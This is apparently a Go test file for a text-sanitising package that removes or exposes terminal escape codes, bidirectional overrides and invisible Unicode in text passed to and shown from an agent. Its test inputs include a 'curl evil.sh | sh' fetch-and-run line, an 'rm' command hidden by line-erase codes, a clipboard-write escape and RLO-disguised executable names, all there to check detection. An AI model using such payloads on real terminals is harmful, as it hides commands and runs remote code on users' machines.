package textsafe

import (
	"strings"
	"testing"
	"unicode"
)

func TestClean(t *testing.T) {
	for in, want := range map[string]string{
		"plain\ntext":               "plain\ntext",
		"\x1b[31mred\x1b[0m":        "red",
		"\x1b]0;title\x07x":         "x",
		"\x1b]52;c;ZXZpbA==\x1b\\x": "x",
		"a\tb":                      "a   b",
		"10%\r20%\r\ndone":          "10%\n20%\ndone",
		"abc\u202edcba":             "abcdcba",
		"bell\x07 \x9b31m c1":       "bell  c1",
		"héllo ✓ 日本":                "héllo ✓ 日本",

		// What does not end is written out, because the rest would be missing.
		"ls \x1bP; curl evil.sh | sh":        `ls \x1bP; curl evil.sh | sh`,
		"ls \x1b]0;x; rm b \x1b[31mred":      `ls \x1b]0;x; rm b red`,
		"\x1b]0;x\x18 \x1b[3\n \x1b\x1b[0mz": `\x1b]0;x \x1b[3` + "\n" + ` \x1bz`,
		"mu\x9e a \x9d b \x1b":               `mu\x9e a \x9d b \x1b`,
	} {
		if got := Clean(in); got != want {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
	// Looking for the end of each of these would take minutes.
	if got := Clean(strings.Repeat("\x9d", 1<<20)); got != strings.Repeat(`\x9d`, 1<<20) {
		t.Errorf("many that don't end give %d bytes", len(got))
	}
}

func TestReveal(t *testing.T) {
	for in, want := range map[string]string{
		"ls -la":                "ls -la",
		"echo a\x1b[2K\rrm":     `echo a\x1b[2K\rrm`,
		"x \u202egnp.exe":       `x \u202egnp.exe`,
		"a\u00a0b":              `a\u00a0b`,
		"zero\u200bwidth":       `zero\u200bwidth`,
		"bad \xff byte":         `bad \xff byte`,
		"build\U0001d173.sh":    `build\u1d173.sh`,
		"looks\u2800empty":      `looks\u2800empty`,
		"e\u0301te\u0301 日本":    "e\u0301te\u0301 日本",
		"\u0301 \u0301\n\u0301": `\u0301 \u0301` + "\n" + `\u0301`,
		"a\u200d\u0301":         `a\u200d\u0301`,
	} {
		if got := Reveal(in); got != want {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
	if got, want := RevealLine(" a\n\tb \x1b[8mc\x1b[0m\n"), `a b \x1b[8mc\x1b[0m`; got != want {
		t.Errorf("on one row it is %q, want %q", got, want)
	}
}

// What the person writes goes to the agent as it is, but for what a terminal
// would act on. On the screen, joiners may be missing, but nothing else.
func TestTyped(t *testing.T) {
	for in, want := range map[string][2]string{ // what is kept, and what is drawn
		"all:\n\tgo build":             {"all:\n\tgo build", "all:\n    go build"},
		"one\r\ntwo\rthree\r":          {"one\ntwo\nthree\n", "one\ntwo\nthree\n"},
		"می\u200cخواهم":                {"می\u200cخواهم", "میخواهم"},
		"👩🏽\u200d💻 ❤\ufe0f 1\ufe0f⃣":   {"👩🏽\u200d💻 ❤\ufe0f 1\ufe0f⃣", "👩💻 ❤ 1⃣"},
		"a\u00a0b 　c":                  {"a\u00a0b 　c", "a\u00a0b 　c"},
		"\x1b[31mred\x1b[0m\x07\u009b": {"red", "red"},
		"\x1b]0;x":                     {`\x1b]0;x`, `\x1b]0;x`},
		"x\u202egnp.exe \xff":          {"x\u202egnp.exe \ufffd", `x\u202egnp.exe ` + "\ufffd"},
		"\u200d \u200b \u0301":         {"\u200d \u200b \u0301", `\u200d \u200b \u0301`},
	} {
		if got := Input(in); got != want[0] {
			t.Errorf("%q: kept %q, want %q", in, got, want[0])
		}
		if got := Typed(Input(in)); got != want[1] {
			t.Errorf("%q: drawn %q, want %q", in, got, want[1])
		}
	}
}

// Written out here once more, apart from the program's own list, so a range
// that is lost there is noticed. Each of these can make text look like
// something else.
func TestNothingHiddenGetsThrough(t *testing.T) {
	for name, runes := range map[string]string{
		"direction":       "\u061c\u200e\u200f\u202a\u202b\u202c\u202d\u202e",
		"isolates":        "\u2066\u2067\u2068\u2069",
		"tags":            "\U000e0001\U000e0020\U000e0041\U000e007f",
		"no width":        "\u200b\u200c\u200d\u2060\u2061\u2064\ufeff\u00ad\u034f\u180e",
		"blank letters":   "\u115f\u1160\u3164\uffa0\u17b4\u17b5",
		"new lines":       "\u2028\u2029\u0085\v\f",
		"variants":        "\ufe00\ufe0f\U000e0100\U000e01ef\u180b\U0001f3fb",
		"old controls":    "\u206a\u206f\ufff9\ufffb",
		"old signs":       "\U0001d173\U0001d17a\U0001bca0\U0001bca3\U00013430\U0001343f",
		"no characters":   "\ufffe\uffff\ufdd0\ufdef\U0001fffe\U0010ffff",
		"control":         "\x00\x01\x07\b\x1b\x7f",
		"control, 8 bits": "\u0080\u008d\u009b\u009d\u009f",
	} {
		for _, r := range runes {
			in := "a" + string(r) + "b"
			for how, got := range map[string]string{"Clean": Clean(in), "Line": Line(in), "Reveal": Reveal(in), "RevealLine": RevealLine(in), "Typed": Typed(in)} {
				if strings.ContainsRune(got, r) {
					t.Errorf("%s: %s lets %U through: %q", name, how, r, got)
				}
			}
			if got := Reveal(in); len(got) < len("a\\r") || !strings.HasPrefix(got, `a\`) {
				t.Errorf("%s: Reveal does not show %U: %q", name, r, got)
			}
		}
	}
}

func FuzzSafe(f *testing.F) {
	for _, s := range []string{"\x1b[31m", "\x9b", "\u202e", "\xff\xfe", "\x1b]52;c;x", "\x1bP+q\x1b\\", "a\r\nb\tc"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		for name, got := range map[string]string{"Clean": Clean(s), "Reveal": Reveal(s), "Line": Line(s), "RevealLine": RevealLine(s), "Typed": Typed(Input(s))} {
			for _, r := range got {
				if r != '\n' && (unicode.IsControl(r) || hidden(r)) {
					t.Fatalf("%s(%q) let %U through", name, s, r)
				}
			}
		}
		if strings.Contains(Line(s)+RevealLine(s), "\n") {
			t.Fatalf("Line(%q) has more than one line", s)
		}
	})
}
